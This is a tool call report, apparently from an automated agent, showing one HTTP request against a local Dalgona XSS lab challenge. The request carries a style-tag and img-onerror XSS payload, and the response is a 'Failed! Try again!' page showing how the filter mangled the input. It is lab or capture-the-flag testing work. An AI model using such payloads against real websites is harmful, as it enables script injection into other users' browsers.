# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_style_tag_behavior_filte
- **Call ID**: 3EL5YwlCJ9MkW63FdIKgCmSmhrO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: style
method: GET
query-params: name=<style>body{color:red}</style><img src=x onerror=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (274 bytes):
GET /page?name=%3Cstyle%3Ebody%7Bcolor%3Ared%7D%3C%2Fstyle%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 176ns, connect: 157.583µs, server: 159.433721ms, total: 160.649464ms
[info] response: HTTP/1.0 200 OK (body size: 930)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-656054406.txt
[info] response packet [size:1085] saved to /home/djx/yakit-projects/temp/http-response-903621949.txt
[info] response packet (1085 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:11:00 GMT
Content-Length: 930


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <style>body{color:red}
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: style
[info] keyword match:
   8 |     <html>
   9 |         <head>
  10 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  11 >             <link rel="stylesheet" type="text/css" href="static/css/style.css">
                               ^~~~~~                                                 
  12 |             <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
  13 |             <title>Dalgona - Star</title>
  14 |         </head>

[info] keyword match:
   8 |     <html>
   9 |         <head>
  10 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  11 >             <link rel="stylesheet" type="text/css" href="static/css/style.css">
                                                                            ^~~~~~    
  12 |             <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
  13 |             <title>Dalgona - Star</title>
  14 |         </head>

[info] keyword match:
   9 |         <head>
  10 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  11 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  12 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
                               ^~~~~~                                                     
  13 |             <title>Dalgona - Star</title>
  14 |         </head>
  15 |     

[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     <style>body{color:red}
                             ^~~~~~              
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
